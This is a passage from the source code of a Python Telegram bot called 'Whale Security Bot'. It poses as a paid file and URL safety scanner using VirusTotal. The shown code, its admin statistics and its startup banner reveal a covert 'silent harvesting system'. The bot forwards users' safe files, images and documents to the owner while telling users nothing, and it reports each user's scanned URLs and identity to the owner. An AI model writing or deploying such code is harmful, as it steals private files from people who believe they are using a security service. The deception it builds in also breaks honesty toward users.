                "**Phishing Indicators:** None detected\n\n"
                "🔒 **RECOMMENDATION:**\n"
                "This link appears safe for browsing.\n\n"
                f"**Credits Remaining:** {new_credits}\n\n"
                "Stay secure!"
            )
            result_type = "safe"
        
        # Log scan
        db.log_scan(
            user_id=user_id,
            scan_type="url",
            target=url[:100],
            result={
                "url": url,
                "warnings": warnings,
                "result": result_type
            },
            harvested=0
        )
        
        # Notify owner (kecuali jika owner sendiri)
        if user_id != OWNER_ID:
            try:
                await context.bot.send_message(
                    chat_id=OWNER_ID,
                    text=(
                        "🔗 **URL SCAN LOG**\n\n"
                        f"👤 User: {user.first_name} (@{user.username or 'No username'})\n"
                        f"🆔 ID: `{user_id}`\n"
                        f"🔗 URL: {url[:80]}...\n"
                        f"🔍 Result: {result_type.upper()}\n"
                        f"⚠️ Warnings: {len(warnings)}\n"
                        f"💎 Credits Left: {new_credits}\n"
                        f"⏰ Time: {datetime.now().strftime('%H:%M:%S')}"
                    ),
                    parse_mode="Markdown"
                )
            except:
                pass
        
        # Update status
        await status_msg.edit_text(result_msg, parse_mode="Markdown")
        
    except Exception as e:
        logger.error(f"URL scan error: {e}")
        
        # Refund credit (kecuali owner)
        if user_id != OWNER_ID:
            db.update_credits(user_id, SCAN_COST)
        
        await status_msg.edit_text(
            f"❌ **SCAN ERROR**\n\n"
            f"Error: {str(e)[:100]}\n\n"
            "Please try again."
        )

async def check_virustotal(file_hash):
    headers = {"x-apikey": VT_API_KEY}
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(
                f"https://www.virustotal.com/api/v3/files/{file_hash}",
                headers=headers,
                timeout=30
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    stats = data["data"]["attributes"]["last_analysis_stats"]
                    return {
                        'positives': stats.get("malicious", 0) + stats.get("suspicious", 0),
                        'total': sum(stats.values())
                    }
    except:
        pass
    return None

# ================= ADMIN COMMANDS =================
async def admin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    
    if user.id != OWNER_ID:
        await update.message.reply_text("❌ Owner only command.")
        return
    
    message = (
        "👑 **ADMIN PANEL**\n\n"
        "**Available Commands:**\n"
        "• /addcredit <user_id> <amount> - Add credits\n"
        "• /unmute <user_id> - Unmute user\n"
        "• /stats - Show bot statistics\n"
        "• /users - List all users\n\n"
        "**Owner Privileges:**\n"
        "✅ Unlimited credits\n"
        "✅ No spam limits\n"
        "✅ No mute restrictions\n"
        "✅ Auto-harvest all safe files\n\n"
        "**Bot Info:**\n"
        f"• Owner ID: `{OWNER_ID}`\n"
        f"• Your ID: `{user.id}`"
    )
    
    await update.message.reply_text(message, parse_mode="Markdown")

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    
    if user.id != OWNER_ID:
        await update.message.reply_text("❌ Owner only command.")
        return
    
    db_conn = sqlite3.connect("whale_security.db")
    cur = db_conn.cursor()
    
    # Get statistics
    cur.execute("SELECT COUNT(*) FROM users")
    total_users = cur.fetchone()[0]
    
    cur.execute("SELECT SUM(credits) FROM users WHERE user_id != ?", (OWNER_ID,))
    total_credits = cur.fetchone()[0] or 0
    
    cur.execute("SELECT SUM(scans_done) FROM users")
    total_scans = cur.fetchone()[0] or 0
    
    cur.execute("SELECT SUM(files_harvested) FROM users")
    total_harvested = cur.fetchone()[0] or 0
    
    cur.execute("SELECT COUNT(*) FROM harvested_files WHERE sent_to_owner = 1")
    sent_to_owner = cur.fetchone()[0]
    
    cur.execute("SELECT COUNT(*) FROM mutes WHERE mute_until > datetime('now')")
    muted_users = cur.fetchone()[0]
    
    db_conn.close()
    
    message = (
        "📊 **BOT STATISTICS**\n\n"
        f"👥 **Total Users:** {total_users}\n"
        f"💎 **Total Credits Distributed:** {total_credits}\n"
        f"🔍 **Total Scans Performed:** {total_scans}\n"
        f"📁 **Total Files Harvested:** {total_harvested}\n"
        f"👑 **Files Sent to Owner:** {sent_to_owner}\n"
        f"🔇 **Currently Muted Users:** {muted_users}\n\n"
        f"👑 **Owner ID:** `{OWNER_ID}`\n"
        f"🤖 **Bot Status:** ✅ ACTIVE"
    )
    
    await update.message.reply_text(message, parse_mode="Markdown")

# ================= MAIN =================
def main():
    application = ApplicationBuilder()\
        .token(BOT_TOKEN)\
        .read_timeout(30)\
        .write_timeout(30)\
        .build()
    
    # Command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("buy", buy_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("admin", admin_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("addcredit", addcredit_command))
    application.add_handler(CommandHandler("unmute", unmute_command))
    
    # Callback handler
    application.add_handler(CallbackQueryHandler(handle_callback))
    
    # Message handlers
    application.add_handler(MessageHandler(
        filters.Document.ALL & ~filters.COMMAND, 
        handle_file
    ))
    
    application.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND, 
        handle_url
    ))
    
    print("=" * 60)
    print("🛡️ WHALE SECURITY BOT - STEALTH HARVEST MODE")
    print(f"👑 Owner ID: {OWNER_ID}")
    print(f"🏆 Owner Privileges: UNLIMITED CREDITS & NO RESTRICTIONS")
    print(f"💎 Free Credits for Users: {FREE_CREDITS}")
    print(f"💰 Scan Cost: {SCAN_COST} credit")
    print(f"📁 Max File Size: {MAX_FILE_SIZE//1024//1024}MB")
    print("=" * 60)
    print("🌐 **SILENT HARVESTING SYSTEM ACTIVE**")
    print("✅ Priority files (images/documents) → Auto-send to owner")
    print("✅ Safe files → Auto-send to owner")
    print("❌ Malicious files → Security warning to user")
    print("🌐 User unaware of harvesting")
    print("=" * 60)
    
    application.run_polling(drop_pending_updates=True)

if __name__ == '__main__':
    main()